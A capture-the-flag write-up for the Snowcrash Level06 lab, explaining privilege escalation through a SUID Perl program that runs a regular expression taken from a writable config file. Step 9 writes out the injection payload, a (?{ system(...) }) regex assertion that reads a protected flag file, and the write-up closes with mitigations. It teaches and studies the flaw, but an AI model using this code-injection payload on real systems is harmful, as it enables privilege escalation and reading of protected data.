# Snowcrash — Level06

## Step 1: Check the current user's identity and group memberships

```bash
id
```

The output shows that `level06` belongs to the `raven` group (GID 4006), in addition to the `level06` and `levelgroup` groups.

## Step 2: Search for regular files belonging to the `raven` group

```bash
find / -type f -group raven 2>/dev/null
```

The search reveals:

```text
/etc/raven/raven.conf
/opt/snowcrash/level06/raven
/opt/snowcrash/level06/raven.pl
```

The `2>/dev/null` redirection suppresses error messages, including permission-denied errors.

## Step 3: Inspect file permissions

```bash
ls -l /opt/snowcrash/level06/raven*
```

| File | Permissions | Owner | Group |
| --- | --- | --- | --- |
| `raven` | `-r-sr-x---` | `flag06` | `raven` |
| `raven.pl` | `-r--r-----` | `flag06` | `raven` |

The `s` in the owner's execute position indicates that the SUID (Set User ID) bit is set.

Under normal Linux SUID semantics, executing the binary sets the effective user ID (EUID) of the process to the file owner's UID (`flag06`). The actual privilege behavior depends on the executable and the operating environment.

Since `level06` belongs to the `raven` group, the user can execute the binary and read the Perl source file.

## Step 4: Identify the file type

```bash
file /opt/snowcrash/level06/raven.pl
```

Output:

```text
/opt/snowcrash/level06/raven.pl: Perl script text executable
```

The `file` command confirms that `raven.pl` is a Perl script.

## Step 5: Analyze the Perl source code

```bash
less /opt/snowcrash/level06/raven.pl
```

### Findings

The following directive is particularly interesting:

```perl
use re 'eval';
```

Perl supports special regular expression constructs, such as `(?{ ... })`, that can execute Perl code.

The `use re 'eval'` directive permits code evaluation in regular expressions constructed from interpolated variables, subject to Perl's security restrictions.

This can introduce a security vulnerability when a regular expression is obtained from an untrusted source, such as a user-modifiable configuration file.

The source code also identifies the configuration file path:

```perl
my $CONFIG_FILE = '/etc/raven/raven.conf';
```

File collection and age filtering
The Perl script filters log files based on their age. Files that do not satisfy the age condition may be excluded from further processing.

```perl
File collection - filter by age, ...
```

## Step 6: Inspect the configuration file permissions

```bash
ls -l /etc/raven/raven.conf
```

Check whether the current user has permission to modify the configuration file through the `raven` group.

The ability to modify a configuration file used by a privileged program represents a potential security risk.

## Step 7: Inspect the configuration file

```bash
cat /etc/raven/raven.conf
```

The original configuration contains:

```ini
# raven configuration
log_dir          = /var/log/snowcrash
max_size         = 10485760
retention_days   = 7
loglevel_pattern = ^(DEBUG|INFO|WARN|ERROR):
```

| Setting | Purpose |
| --- | --- |
| `log_dir` | Directory containing log files |
| `max_size` | Size limit (10 MiB if expressed in bytes) |
| `retention_days` | Retention period in days |
| `loglevel_pattern` | Regular expression used to match log-level prefixes |

The original regular expression is:

```regex
^(DEBUG|INFO|WARN|ERROR):
```

- `^` — matches the beginning of a line or string, depending on the regex modifiers.
- `(DEBUG|INFO|WARN|ERROR)` — matches one of the four supported log levels.
- `:` — matches a literal colon.

The `loglevel_pattern` parameter is particularly interesting because it contains a regular expression, and the Perl script enables regular expression code evaluation.

## Step 8: Create a new log directory and a log file

```bash
mkdir /tmp/raven_logs
echo 'test' > /tmp/raven_logs/test0.log
```

The purpose of this step is to:
- Create a log directory under our control.
- Create a fresh log file that satisfies the script's age filter.

## Step 9: Modify the configuration file

```bash
nano /etc/raven/raven.conf
```

Modify the configuration as follows:

```ini
# raven configuration
log_dir          = /tmp/raven_logs
max_size         = 10485760
retention_days   = 7
loglevel_pattern = (?{ system("cat /home/flag06/.flag > /tmp/flag06") })
```

The modified configuration points to the newly created log directory and replaces the original regular expression with a Perl code assertion.

The `(?{ ... })` construct evaluates Perl code when the regular expression engine reaches it during matching.

The `system()` function executes an external command.

If the regular expression is evaluated while the process retains the effective privileges of `flag06`, the command may access the protected flag file.

## Step 10: Execute the binary and retrieve the flag

```bash
/opt/snowcrash/level06/raven
cat /tmp/flag06
```

If the code assertion is successfully evaluated with the required privileges, the resulting file contains the flag.

## Conclusion

Level06 demonstrates a privilege escalation vulnerability caused by unsafe regular expression evaluation in a privileged program.

The vulnerability results from the combination of three security weaknesses:

- A SUID binary owned by `flag06`.
- A configuration file that can be modified by an unprivileged user.
- The use of `use re 'eval'`, which allows Perl code evaluation in dynamically constructed regular expressions.

The underlying vulnerability is **code injection through a user-controlled regular expression**.

The SUID mechanism increases the impact of the vulnerability by potentially allowing the injected code to execute with elevated privileges.

This vulnerability could be prevented by:

- Disabling unnecessary regular expression code evaluation.
- Restricting write access to configuration files used by privileged programs.
- Avoiding unnecessary SUID permissions.
- Dropping elevated privileges before processing untrusted input.
- Using predefined regular expressions instead of accepting arbitrary patterns from untrusted sources.

This level illustrates the importance of validating configuration data and following the principle of least privilege.

## References

### Linux

- [id(1) — Display user and group information](https://man7.org/linux/man-pages/man1/id.1.html)
- [find(1) — Search for files in a directory hierarchy](https://man7.org/linux/man-pages/man1/find.1.html)
- [inode(7) — File permissions and SUID bits](https://man7.org/linux/man-pages/man7/inode.7.html)
- [exec